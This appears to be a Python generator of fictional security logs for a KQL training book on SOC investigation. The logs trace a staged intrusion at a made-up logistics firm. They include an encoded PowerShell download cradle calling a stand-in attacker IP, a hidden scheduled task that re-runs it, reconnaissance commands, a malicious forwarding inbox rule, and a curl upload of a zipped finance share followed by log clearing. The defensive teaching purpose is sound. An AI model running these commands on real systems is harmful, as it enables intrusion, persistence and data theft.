"""
Harbourlight Logistics - mock security logs for "KQL for SOC Analysts" by Adam Ward.

Everything here is fictional:
  - domain harbourlight.example (reserved by RFC 2606, can never be a real company)
  - public IPs come only from the documentation ranges in RFC 5737
    (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24)
  - all people are invented

The random seed is fixed, so every run produces exactly the same rows.
That keeps every answer printed in the book correct for every reader.

Run:  python3 generate_harbourlight.py  (writes CSV files to ../data)
"""

import base64
import csv
import json
import os
import random
import uuid
from datetime import datetime, timedelta, timezone

SEED = 20261201
rng = random.Random(SEED)

OUT = os.path.join(os.path.dirname(__file__), "..", "data")
os.makedirs(OUT, exist_ok=True)

START = datetime(2026, 11, 1, tzinfo=timezone.utc)   # Day 1
DAYS = 30                                             # Day 1..30 (1-30 Nov 2026)
DOMAIN = "harbourlight.example"

def day(n, h=0, m=0, s=0):
    """Timestamp for lab day n (1-based) at h:m:s UTC."""
    return START + timedelta(days=n - 1, hours=h, minutes=m, seconds=s)

def ts(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%SZ")

def is_workday(n):
    return day(n).weekday() < 5

def guid():
    return str(uuid.UUID(int=rng.getrandbits(128)))

# --------------------------------------------------------------------------
# People and devices
# --------------------------------------------------------------------------
FIRST = ["Amelia","Oliver","Isla","Harry","Ava","Jack","Mia","Noah","Ella","Leo","Grace","Oscar",
         "Freya","Arthur","Lily","Theo","Ivy","Finley","Rosie","Alfie","Sophie","Callum","Hannah",
         "Euan","Zara","Rory","Leah","Kieran","Erin","Ryan","Chloe","Liam","Megan","Aidan","Niamh",
         "Owen","Holly","Ewan","Abbie","Fraser","Yasmin","Imran","Amira","Tariq","Priya","Ravi",
         "Chen","Mei","Kofi","Ama","Tomasz","Ola","Marek","Elena","Luca","Sofia","Mateo","Ines",
         "Samir","Leila","Joel","Beth","Connor","Kirsty","Declan","Shona","Ruairidh","Morag","Iain","Fiona"]
LAST = ["Campbell","Stewart","Robertson","Thomson","Anderson","Scott","Murray","MacDonald","Reid",
        "Clark","Ross","Young","Mitchell","Watson","Paterson","Morrison","Fraser","Hughes","Walker",
        "Hamilton","Graham","Kerr","Ahmed","Hussain","Patel","Begum","Nowak","Kowalski","Rossi",
        "Mensah","Owusu","Wong","Li","Silva","Garcia","Novak","Byrne","Doyle","Quinn","Lindsay",
        "Kennedy","Gray","Duncan","Bell","Ferguson","Shaw","Hunter","Wallace","Simpson","Boyd"]

DEPTS = [("Finance", 12), ("Sales", 20), ("Operations", 40), ("Warehouse", 35),
         ("IT", 8), ("HR", 6), ("Executive", 5), ("Customer Service", 24)]

# Named characters used by the story (fixed so the book can refer to them)
STORY_PEOPLE = {
    "Finance": ["Daniel Reeve", "Maria Santos", "Lucy Martin"],
    "Sales": ["Tom Hughes"],
    "IT": ["Nadia Khan"],
}

users = []
used = set()
for dept, count in DEPTS:
    fixed = STORY_PEOPLE.get(dept, [])
    names = list(fixed)
    while len(names) < count:
        n = f"{rng.choice(FIRST)} {rng.choice(LAST)}"
        if n not in used and n not in names:
            names.append(n)
    for n in names:
        used.add(n)
        f, l = n.split(" ", 1)
        upn = f"{f.lower()}.{l.lower()}@{DOMAIN}"
        users.append({"name": n, "upn": upn, "dept": dept,
                      "sam": f"{f[0].lower()}{l.lower()}"})

def user(name):
    return next(u for u in users if u["name"] == name)

DANIEL = user("Daniel Reeve")
MARIA = user("Maria Santos")
LUCY = user("Lucy Martin")
TOM = user("Tom Hughes")
NADIA = user("Nadia Khan")
FINANCE = [u for u in users if u["dept"] == "Finance"]

# Laptops for everyone except warehouse staff (they share kiosks)
laptop_no = 1
for u in users:
    if u["dept"] == "Warehouse":
        u["device"] = f"HL-WH-{rng.randint(1, 10):02d}"
        u["ip"] = f"10.30.0.{10 + rng.randint(1, 10)}"
        u["remote"] = False
    else:
        u["device"] = f"HL-LT-{laptop_no:03d}"
        u["ip"] = f"10.10.{laptop_no // 200}.{laptop_no % 200 + 10}"
        laptop_no += 1
        u["remote"] = rng.random() < 0.35          # works from home some days
    u["home_ip"] = f"198.51.100.{rng.randint(10, 140)}"

# Make Daniel's laptop predictable for the book
DANIEL["device"], DANIEL["ip"] = "HL-LT-031", "10.10.0.41"

SERVERS = {"HL-DC01": "10.20.0.10", "HL-FS01": "10.20.0.11", "HL-APP01": "10.20.0.12"}
OFFICE_IP, WAREHOUSE_IP = "192.0.2.10", "192.0.2.20"
GATEWAY_IP = "10.99.0.5"                       # Harbourlight Remote Desktop Gateway (internal side)
BACKUP_IP = "192.0.2.250"                      # cloud backup provider
ATTACKER_IP = "203.0.113.66"                   # the intruder
SPRAY_IP = "203.0.113.45"                      # an unrelated password-spray bot
EXFIL_IP = "203.0.113.200"                     # upload.quickshare.example
PHISH_DOMAIN = "hl-invoices.example"

# --------------------------------------------------------------------------
# Table writers
# --------------------------------------------------------------------------
tables = {}

def add(table, row):
    tables.setdefault(table, []).append(row)

EDGE_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36 Edg/130.0.0.0"
IOS_UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148"
LINUX_FF_UA = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"

RESULT_TEXT = {
    "0": "Success",
    "50126": "Invalid username or password",
    "50074": "Strong authentication is required",
    "500121": "Authentication failed during strong authentication request",
    "50053": "Account is locked",
}

APPS = ["Microsoft Outlook", "Microsoft Teams", "SharePoint Online", "Harbourlight Portal", "OneDrive"]

def signin(t, u, ip, country, city, result="0", app=None, ua=EDGE_UA, os_="Windows 10",
           browser="Edge 130.0", mfa=True, device_id=None):
    add("SigninLogs", {
        "TimeGenerated": ts(t),
        "UserPrincipalName": u["upn"] if isinstance(u, dict) else u,
        "UserDisplayName": u["name"] if isinstance(u, dict) else "",
        "AppDisplayName": app or rng.choice(APPS),
        "IPAddress": ip,
        "Location": country,
        "ResultType": result,
        "ResultDescription": RESULT_TEXT[result],
        "AuthenticationRequirement": "multiFactorAuthentication" if mfa else "singleFactorAuthentication",
        "ClientAppUsed": "Browser" if "Mozilla" in ua else "Mobile Apps and Desktop clients",
        "UserAgent": ua,
        "DeviceDetail": json.dumps({"operatingSystem": os_, "browser": browser,
                                    "deviceId": device_id or ""}),
        "LocationDetails": json.dumps({"city": city, "countryOrRegion": country}),
        "CorrelationId": guid(),
    })

# --------------------------------------------------------------------------
# 1. Normal sign-in activity
# --------------------------------------------------------------------------
for n in range(1, DAYS + 1):
    for u in users:
        if not is_workday(n) and rng.random() > 0.08:
            continue
        if u is TOM and 10 <= n <= 14:
            continue                              # Tom is travelling (handled below)
        home = u["remote"] and rng.random() < 0.4
        ip = u["home_ip"] if home else (WAREHOUSE_IP if u["dept"] == "Warehouse" else OFFICE_IP)
        city = "Manchester" if (home and rng.random() < 0.3) else "London"
        for _ in range(rng.randint(1, 4)):
            t = day(n, rng.randint(7, 17), rng.randint(0, 59), rng.randint(0, 59))
            r = rng.random()
            result = "0" if r < 0.93 else ("50126" if r < 0.975 else "50074")
            mobile = rng.random() < 0.12
            signin(t, u, ip, "GB", city, result,
                   ua=IOS_UA if mobile else EDGE_UA,
                   os_="iOS 18" if mobile else "Windows 10",
                   browser="Mobile Safari" if mobile else "Edge 130.0",
                   device_id="" if mobile else u["device"])

# Decoy: Tom Hughes really is in Madrid for a sales trip (days 10-14)
for n in range(10, 15):
    for _ in range(rng.randint(2, 4)):
        t = day(n, rng.randint(8, 18), rng.randint(0, 59))
        signin(t, TOM, "198.51.100.150", "ES", "Madrid", "0", device_id=TOM["device"])

# Lucy Martin locks herself out on the morning of day 9 (a Monday)
for i in range(6):
    signin(day(9, 8, 2 + i, 10), LUCY, OFFICE_IP, "GB", "London", "50126", app="Microsoft Outlook",
           device_id=LUCY["device"])
for i in range(3):
    signin(day(9, 8, 9 + i * 2, 30), LUCY, OFFICE_IP, "GB", "London", "50053", app="Microsoft Outlook",
           device_id=LUCY["device"])

# Unrelated password spray on day 12: one guess against 40 accounts in ~20 minutes
spray_targets = rng.sample([u for u in users if u["dept"] != "Executive"], 40)
for i, u in enumerate(spray_targets):
    signin(day(12, 3, 14, 0) + timedelta(seconds=30 * i), u, SPRAY_IP, "US", "Ashburn", "50126",
           app="Microsoft Outlook", ua="python-requests/2.32.3", os_="", browser="", mfa=False)

# --------------------------------------------------------------------------
# 2. Email
# --------------------------------------------------------------------------
NEWSLETTER = ["Weekly operations update", "Team lunch on Friday", "Shift rota for next week",
              "Customer feedback summary", "Quarterly targets", "IT maintenance tonight",
              "Training reminder: fire safety", "Payroll dates for December",
              "Your invoices are ready", "Invoice INV-1188 paid - thank you", "Re: invoice query",
              "Delivery schedule changes", "New starter introductions", "Holiday request approved"]
SENDERS = [("updates@harbourlight.example", "harbourlight.example"),
           ("noreply@courier-partner.example", "courier-partner.example"),
           ("billing@supplier-one.example", "supplier-one.example"),
           ("news@logistics-weekly.example", "logistics-weekly.example")]

def email(t, sender, sdomain, sender_ip, rcpt, subject, delivery="Delivered", threat="", urls=None,
          attachments=0):
    mid = guid()
    add("EmailEvents", {
        "TimeGenerated": ts(t), "NetworkMessageId": mid, "SenderFromAddress": sender,
        "SenderFromDomain": sdomain, "SenderIPv4": sender_ip, "RecipientEmailAddress": rcpt,
        "Subject": subject, "DeliveryAction": delivery, "ThreatTypes": threat,
        "AttachmentCount": attachments, "UrlCount": len(urls or []),
    })
    for url in urls or []:
        add("EmailUrlInfo", {"TimeGenerated": ts(t), "NetworkMessageId": mid, "Url": url,
                             "UrlDomain": url.split("/")[2]})
    return mid

for n in range(1, DAYS + 1):
    for u in users:
        k = rng.randint(2, 6) if is_workday(n) else rng.randint(0, 1)
        for _ in range(k):
            t = day(n, rng.randint(6, 19), rng.randint(0, 59), rng.randint(0, 59))
            s, d = rng.choice(SENDERS)
            subj = rng.choice(NEWSLETTER)
            r = rng.random()
            if r < 0.04:
                email(t, f"promo{rng.randint(1,99)}@deals-now.example", "deals-now.example",
                      f"198.51.100.{rng.randint(200,250)}", u["upn"], "You have won a voucher!",
                      delivery="Junked", threat="Spam", urls=["https://deals-now.example/claim"])
                continue
            url = None
            if rng.random() < 0.25:
                url = [f"https://{d}/view/{rng.randint(1000, 9999)}"]
            mid = email(t, s, d, "192.0.2.30" if d == DOMAIN else f"198.51.100.{rng.randint(160,199)}",
                        u["upn"], subj, urls=url)
            if url and rng.random() < 0.3:
                add("UrlClickEvents", {"TimeGenerated": ts(t + timedelta(minutes=rng.randint(1, 90))),
                                       "AccountUpn": u["upn"], "Url": url[0], "ActionType": "ClickAllowed",
                                       "IPAddress": OFFICE_IP, "NetworkMessageId": mid})

# THE PHISH - day 18 (Wednesday 18 Nov) 09:12, to all 12 finance staff
PHISH_URL = f"https://{PHISH_DOMAIN}/secure/login?inv=20431"
phish_ids = {}
for i, u in enumerate(FINANCE):
    phish_ids[u["upn"]] = email(day(18, 9, 12, 5 + i), f"accounts@{PHISH_DOMAIN}", PHISH_DOMAIN,
                                "203.0.113.77", u["upn"],
                                "Invoice INV-20431 overdue - action needed", urls=[PHISH_URL])
add("UrlClickEvents", {"TimeGenerated": ts(day(18, 9, 31, 12)), "AccountUpn": DANIEL["upn"],
                       "Url": PHISH_URL, "ActionType": "ClickAllowed", "IPAddress": OFFICE_IP,
                       "NetworkMessageId": phish_ids[DANIEL["upn"]]})
add("UrlClickEvents", {"TimeGenerated": ts(day(18, 10, 5, 44)), "AccountUpn": MARIA["upn"],
                       "Url": PHISH_URL, "ActionType": "ClickAllowed", "IPAddress": OFFICE_IP,
                       "NetworkMessageId": phish_ids[MARIA["upn"]]})

# --------------------------------------------------------------------------
# 3. The stolen account (day 18-19)
# --------------------------------------------------------------------------
# Daniel is in the London office that morning
signin(day(18, 8, 55, 3), DANIEL, OFFICE_IP, "GB", "London", "0", app="Microsoft Outlook",
       device_id=DANIEL["device"])
# MFA fatigue: three denied prompts, then an approval
for (h, m) in [(11, 40), (11, 42), (11, 45)]:
    signin(day(18, h, m, 20), DANIEL, ATTACKER_IP, "NL", "Amsterdam", "500121", app="Microsoft Outlook",
           ua=LINUX_FF_UA, os_="Linux", browser="Firefox 128.0")
signin(day(18, 11, 47, 51), DANIEL, ATTACKER_IP, "NL", "Amsterdam", "0", app="Microsoft Outlook",
       ua=LINUX_FF_UA, os_="Linux", browser="Firefox 128.0")
signin(day(19, 7, 10, 2), DANIEL, ATTACKER_IP, "NL", "Amsterdam", "0", app="Microsoft Outlook",
       ua=LINUX_FF_UA, os_="Linux", browser="Firefox 128.0")
signin(day(21, 13, 58, 40), DANIEL, ATTACKER_IP, "NL", "Amsterdam", "0",
       app="Harbourlight Remote Desktop Gateway", ua=LINUX_FF_UA, os_="Linux", browser="Firefox 128.0")

# --------------------------------------------------------------------------
# 4. Office / mailbox activity
# --------------------------------------------------------------------------
OPS = [("MailItemsAccessed", "Exchange"), ("FileAccessed", "SharePoint"), ("FileModified", "SharePoint"),
       ("FileDownloaded", "OneDrive"), ("Send", "Exchange")]
for n in range(1, DAYS + 1):
    if not is_workday(n):
        continue
    for u in users:
        for _ in range(rng.randint(2, 7)):
            op, wl = rng.choice(OPS)
            add("OfficeActivity", {
                "TimeGenerated": ts(day(n, rng.randint(7, 18), rng.randint(0, 59), rng.randint(0, 59))),
                "UserId": u["upn"], "Operation": op, "OfficeWorkload": wl,
                "ClientIP": OFFICE_IP if u["dept"] != "Warehouse" else WAREHOUSE_IP,
                "OfficeObjectId": f"/sites/{u['dept'].replace(' ', '')}/Shared Documents/file{rng.randint(1,400)}.xlsx"
                                  if wl != "Exchange" else "",
                "Parameters": "",
            })
# A legitimate inbox rule (decoy) created by an HR user on day 6
hr_user = next(u for u in users if u["dept"] == "HR")
add("OfficeActivity", {"TimeGenerated": ts(day(6, 10, 22, 0)), "UserId": hr_user["upn"],
                       "Operation": "New-InboxRule", "OfficeWorkload": "Exchange", "ClientIP": OFFICE_IP,
                       "OfficeObjectId": "",
                       "Parameters": json.dumps([{"Name": "Name", "Value": "Move newsletters"},
                                                 {"Name": "SubjectContainsWords", "Value": "newsletter"},
                                                 {"Name": "MoveToFolder", "Value": "Newsletters"}])})
# THE MALICIOUS RULE - day 19 07:15 from the attacker's IP
add("OfficeActivity", {"TimeGenerated": ts(day(19, 7, 15, 38)), "UserId": DANIEL["upn"],
                       "Operation": "New-InboxRule", "OfficeWorkload": "Exchange", "ClientIP": ATTACKER_IP,
                       "OfficeObjectId": "",
                       "Parameters": json.dumps([{"Name": "Name", "Value": "."},
                                                 {"Name": "SubjectOrBodyContainsWords", "Value": "invoice;payment;bank"},
                                                 {"Name": "ForwardTo", "Value": "d.reeve.accounts@freemail.example"},
                                                 {"Name": "MarkAsRead", "Value": "True"}])})
for i in range(57):
    add("OfficeActivity", {"TimeGenerated": ts(day(19, 7, 20, 0) + timedelta(minutes=37 * i)),
                           "UserId": DANIEL["upn"], "Operation": "MailItemsAccessed",
                           "OfficeWorkload": "Exchange", "ClientIP": ATTACKER_IP,
                           "OfficeObjectId": "", "Parameters": ""})

# --------------------------------------------------------------------------
# 5. Audit logs (identity changes)
# --------------------------------------------------------------------------
for n in range(1, DAYS + 1):
    if not is_workday(n):
        continue
    for _ in range(rng.randint(8, 20)):
        target = rng.choice(users)
        op = rng.choice(["Update user", "Reset user password", "Add member to group",
                         "Register security info", "Update user"])
        add("AuditLogs", {"TimeGenerated": ts(day(n, rng.randint(8, 17), rng.randint(0, 59))),
                          "OperationName": op, "InitiatedBy": NADIA["upn"] if op != "Register security info"
                          else target["upn"], "TargetUser": target["upn"], "Result": "success"})

# --------------------------------------------------------------------------
# 6. Endpoint activity
# --------------------------------------------------------------------------
def enc(cmd):
    return base64.b64encode(cmd.encode("utf-16-le")).decode()

def proc(t, device, account, file, cmd, parent, parent_cmd="", folder=None):
    add("DeviceProcessEvents", {
        "TimeGenerated": ts(t), "DeviceName": device, "AccountName": account,
        "FileName": file, "FolderPath": folder or f"C:\\Windows\\System32\\{file}",
        "ProcessCommandLine": cmd, "InitiatingProcessFileName": parent,
        "InitiatingProcessCommandLine": parent_cmd or parent,
    })

def sec(t, computer, eid, account="", logon_type="", ip="", process="", cmd="", parent="", task=""):
    activity = {4624: "4624 - An account was successfully logged on.",
                4625: "4625 - An account failed to log on.",
                4688: "4688 - A new process has been created.",
                4698: "4698 - A scheduled task was created.",
                1102: "1102 - The audit log was cleared."}[eid]
    add("SecurityEvent", {"TimeGenerated": ts(t), "Computer": computer, "EventID": eid,
                          "Activity": activity, "Account": account, "LogonType": logon_type,
                          "IpAddress": ip, "NewProcessName": process, "CommandLine": cmd,
                          "ParentProcessName": parent, "TaskName": task})

def logon(t, device, account, ltype, action="LogonSuccess", remote_ip=""):
    add("DeviceLogonEvents", {"TimeGenerated": ts(t), "DeviceName": device, "AccountName": account,
                              "LogonType": ltype, "ActionType": action, "RemoteIP": remote_ip})

def net(t, device, local_ip, remote_ip, port, proc_name, url=""):
    add("DeviceNetworkEvents", {"TimeGenerated": ts(t), "DeviceName": device, "ActionType": "ConnectionSuccess",
                                "LocalIP": local_ip, "RemoteIP": remote_ip, "RemotePort": port,
                                "RemoteUrl": url, "InitiatingProcessFileName": proc_name})

def fw(t, src, dst, port, sent, received, action="allow", url=""):
    add("CommonSecurityLog", {"TimeGenerated": ts(t), "DeviceVendor": "Harbourlight", "DeviceProduct": "EdgeFirewall",
                              "SourceIP": src, "DestinationIP": dst, "DestinationPort": port,
                              "SentBytes": sent, "ReceivedBytes": received, "DeviceAction": action,
                              "RequestURL": url})

APPS_LAPTOP = [("msedge.exe", "C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe", "explorer.exe"),
               ("outlook.exe", "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "explorer.exe"),
               ("excel.exe", "C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "explorer.exe"),
               ("winword.exe", "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "explorer.exe"),
               ("ms-teams.exe", "C:\\Program Files\\WindowsApps\\MSTeams\\ms-teams.exe", "explorer.exe"),
               ("OneDrive.exe", "C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe", "explorer.exe"),
               ("svchost.exe", "C:\\Windows\\System32\\svchost.exe", "services.exe"),
               ("conhost.exe", "C:\\Windows\\System32\\conhost.exe", "svchost.exe")]
WEB = [("outlook.office365.example", "198.51.100.201"), ("teams.example", "198.51.100.202"),
       ("sharepoint.example", "198.51.100.203"), ("news.example", "198.51.100.204"),
       ("courier-partner.example", "198.51.100.205")]

for n in range(1, DAYS + 1):
    work = is_workday(n)
    for u in users:
        if not work:
            continue
        dev = u["device"]
        acct = u["sam"]
        logon(day(n, rng.randint(7, 9), rng.randint(0, 59)), dev, acct, "Interactive")
        sec(day(n, rng.randint(7, 9), rng.randint(0, 59)), dev, 4624, f"HARBOURLIGHT\\{acct}", "2")
        if rng.random() < 0.05:
            sec(day(n, rng.randint(7, 9), rng.randint(0, 59)), dev, 4625, f"HARBOURLIGHT\\{acct}", "2")
        for _ in range(rng.randint(6, 14)):
            f, path, parent = rng.choice(APPS_LAPTOP)
            t = day(n, rng.randint(8, 17), rng.randint(0, 59), rng.randint(0, 59))
            proc(t, dev, acct, f, f'"{path}"', parent, folder=path)
            if rng.random() < 0.15:
                sec(t, dev, 4688, f"HARBOURLIGHT\\{acct}", process=path, cmd=f'"{path}"',
                    parent=f"C:\\Windows\\{parent}")
        for _ in range(rng.randint(4, 9)):
            host, rip = rng.choice(WEB)
            t = day(n, rng.randint(8, 17), rng.randint(0, 59), rng.randint(0, 59))
            net(t, dev, u["ip"], rip, 443, rng.choice(["msedge.exe", "outlook.exe", "ms-teams.exe"]), host)
            fw(t, u["ip"], rip, 443, rng.randint(2_000, 900_000), rng.randint(20_000, 9_000_000), url=host)

    # Servers: monitoring agent (encoded PowerShell decoy), IT admin scripts, backup
    MON_CMD = "Get-Service | Where-Object Status -eq 'Stopped' | Select-Object Name"
    for srv, sip in SERVERS.items():
        for h in range(0, 24, 4):
            t = day(n, h, 5, rng.randint(0, 59))
            proc(t, srv, "SYSTEM", "powershell.exe",
                 f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {enc(MON_CMD)}",
                 "HLMonitor.exe", "\"C:\\Program Files\\HLMonitor\\HLMonitor.exe\" --service",
                 folder="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
            sec(t, srv, 4688, "NT AUTHORITY\\SYSTEM",
                process="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                cmd=f"powershell.exe -NoProfile -NonInteractive -EncodedCommand {enc(MON_CMD)}",
                parent="C:\\Program Files\\HLMonitor\\HLMonitor.exe")
        if work and rng.random() < 0.6:
            t = day(n, rng.randint(9, 16), rng.randint(0, 59))
            logon(t, srv, NADIA["sam"], "RemoteInteractive", remote_ip=user("Nadia Khan")["ip"])
            sec(t, srv, 4624, f"HARBOURLIGHT\\{NADIA['sam']}", "10", user("Nadia Khan")["ip"])
            proc(t + timedelta(minutes=3), srv, NADIA["sam"], "powershell.exe",
                 "powershell.exe -ExecutionPolicy Bypass -File C:\\IT\\Scripts\\Get-DiskReport.ps1",
                 "explorer.exe", folder="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
    # Nightly backup from the file server: big uploads every night (decoy)
    t = day(n, 1, 0, rng.randint(0, 59))
    proc(t, "HL-FS01", "SYSTEM", "BackupAgent.exe", "\"C:\\Program Files\\HLBackup\\BackupAgent.exe\" --nightly",
         "services.exe", folder="C:\\Program Files\\HLBackup\\BackupAgent.exe")
    net(t, "HL-FS01", SERVERS["HL-FS01"], BACKUP_IP, 443, "BackupAgent.exe", "backup.vaultline.example")
    fw(t + timedelta(minutes=55), SERVERS["HL-FS01"], BACKUP_IP, 443, rng.randint(25, 40) * 1_000_000_000,
       rng.randint(5, 30) * 1_000_000, url="backup.vaultline.example")

# --------------------------------------------------------------------------
# 7. The intrusion on the endpoints (days 21-26)
# --------------------------------------------------------------------------
CRADLE = f"IEX (New-Object Net.WebClient).DownloadString('http://{ATTACKER_IP}/update.ps1')"
t0 = day(21, 14, 1, 12)
logon(t0, "HL-LT-031", DANIEL["sam"], "RemoteInteractive", remote_ip=GATEWAY_IP)
sec(t0, "HL-LT-031", 4624, f"HARBOURLIGHT\\{DANIEL['sam']}", "10", GATEWAY_IP)
steps = [
    (2, "powershell.exe", f"powershell.exe -nop -w hidden -enc {enc(CRADLE)}", "explorer.exe"),
    (4, "whoami.exe", "whoami.exe /all", "powershell.exe"),
    (5, "net.exe", "net.exe group \"Domain Admins\" /domain", "powershell.exe"),
    (6, "nltest.exe", "nltest.exe /dclist:harbourlight", "powershell.exe"),
    (7, "ipconfig.exe", "ipconfig.exe /all", "powershell.exe"),
    (9, "net.exe", "net.exe view \\\\HL-FS01", "powershell.exe"),
]
for mins, f, cmd, parent in steps:
    t = t0 + timedelta(minutes=mins)
    folder = ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" if f == "powershell.exe"
              else f"C:\\Windows\\System32\\{f}")
    proc(t, "HL-LT-031", DANIEL["sam"], f, cmd, parent, folder=folder)
    sec(t, "HL-LT-031", 4688, f"HARBOURLIGHT\\{DANIEL['sam']}", process=folder, cmd=cmd,
        parent=f"C:\\Windows\\System32\\{parent}")
t = t0 + timedelta(minutes=2, seconds=20)
net(t, "HL-LT-031", DANIEL["ip"], ATTACKER_IP, 80, "powershell.exe")
fw(t, DANIEL["ip"], ATTACKER_IP, 80, 412, 48_311, url=f"http://{ATTACKER_IP}/update.ps1")

# Day 23: RDP to the file server + persistence
t1 = day(23, 10, 20, 9)
logon(t1, "HL-FS01", DANIEL["sam"], "RemoteInteractive", remote_ip=DANIEL["ip"])
sec(t1, "HL-FS01", 4624, f"HARBOURLIGHT\\{DANIEL['sam']}", "10", DANIEL["ip"])
TASK_CMD = (f"schtasks.exe /create /tn \"OneDriveSyncHelper\" /tr \"powershell.exe -nop -w hidden -enc "
            f"{enc(CRADLE)}\" /sc daily /st 03:00 /ru SYSTEM")
proc(t1 + timedelta(minutes=4), "HL-FS01", DANIEL["sam"], "schtasks.exe", TASK_CMD, "powershell.exe")
sec(t1 + timedelta(minutes=4), "HL-FS01", 4688, f"HARBOURLIGHT\\{DANIEL['sam']}",
    process="C:\\Windows\\System32\\schtasks.exe", cmd=TASK_CMD,
    parent="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")
sec(t1 + timedelta(minutes=4, seconds=2), "HL-FS01", 4698, f"HARBOURLIGHT\\{DANIEL['sam']}",
    task="\\OneDriveSyncHelper")

# Day 26: compress the finance share and upload it
t2 = day(26, 2, 10, 31)
ZIP_CMD = "7z.exe a -pHarb0ur! C:\\ProgramData\\fin.7z D:\\Shares\\Finance\\*"
UP_CMD = "curl.exe -T C:\\ProgramData\\fin.7z https://upload.quickshare.example/u/8f3k2"
proc(t2, "HL-FS01", "SYSTEM", "7z.exe", ZIP_CMD, "powershell.exe", folder="C:\\ProgramData\\7z.exe")
proc(t2 + timedelta(minutes=14), "HL-FS01", "SYSTEM", "curl.exe", UP_CMD, "powershell.exe")
net(t2 + timedelta(minutes=14, seconds=3), "HL-FS01", SERVERS["HL-FS01"], EXFIL_IP, 443, "curl.exe",
    "upload.quickshare.example")
fw(t2 + timedelta(minutes=41), SERVERS["HL-FS01"], EXFIL_IP, 443, 1_932_735_283, 18_220,
   url="upload.quickshare.example")
sec(t2 + timedelta(minutes=48), "HL-FS01", 1102, f"HARBOURLIGHT\\{DANIEL['sam']}")

# --------------------------------------------------------------------------
# Write CSV files (sorted by time, like a real log)
# --------------------------------------------------------------------------
summary = {}
for name, rows in tables.items():
    rows.sort(key=lambda r: r["TimeGenerated"])
    path = os.path.join(OUT, f"{name}.csv")
    with open(path, "w", newline="", encoding="utf-8") as fh:
        w = csv.DictWriter(fh, fieldnames=list(rows[0].keys()), quoting=csv.QUOTE_MINIMAL)
        w.writeheader()
        w.writerows(rows)
    summary[name] = len(rows)

with open(os.path.join(OUT, "row_counts.json"), "w") as fh:
    json.dump(summary, fh, indent=2)
print(json.dumps(summary, indent=2), "\nTotal rows:", sum(summary.values()))
